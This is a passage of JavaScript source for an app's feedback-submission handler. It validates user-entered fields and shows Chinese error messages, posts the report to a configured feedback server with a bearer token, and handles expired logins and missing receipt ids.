      if (!FEEDBACK_KINDS.has(kind)) throw feedbackFail(400, '请选择反馈类型')
      if (title === '') throw feedbackFail(400, '请填写标题')
      if (title.length > FEEDBACK_MAX_TITLE) throw feedbackFail(400, `标题不能超过 ${FEEDBACK_MAX_TITLE} 字`)
      if (detail === '') throw feedbackFail(400, '请描述你遇到的问题或想要的功能')
      if (detail.length > FEEDBACK_MAX_DETAIL) throw feedbackFail(400, `描述不能超过 ${FEEDBACK_MAX_DETAIL} 字`)
      let body
      try {
        body = await call(`${feedbackBaseOf(settings)}/api/feedback`, {
          method: 'POST',
          headers: { 'content-type': 'application/json', authorization: `Bearer ${auth.token}` },
          body: JSON.stringify({
            kind, title, detail,
            version: String(patch?.version ?? '').slice(0, 64),
            platform: String(patch?.platform ?? '').slice(0, 64),
            page: String(patch?.page ?? '').slice(0, 64),
          }),
        })
      } catch (error) {
        // The collector no longer recognizes this token (it restarted and lost
        // its in-memory sessions, or the 7-day window lapsed). Clear the local
        // copy so the page falls back to "signed out" and the next click starts
        // a fresh device flow, instead of leaving a submit button that can only
        // ever fail.
        if (error?.upstreamStatus === 401) {
          persist({ feedbackAuth: null })
          throw feedbackFail(401, '反馈登录已失效，请重新用 GitHub 登录。')
        }
        throw error
      }
      // No id means it was not stored: a proxy's 200 HTML error page lands here
      // too, and returning an empty receipt would clear the user's text while
      // handing them nothing to follow up with.
      if (typeof body.id !== 'string' || body.id === '') throw feedbackFail(502, '反馈服务器没有返回单号，请稍后重试')
      return { id: body.id }
    },
  }
}
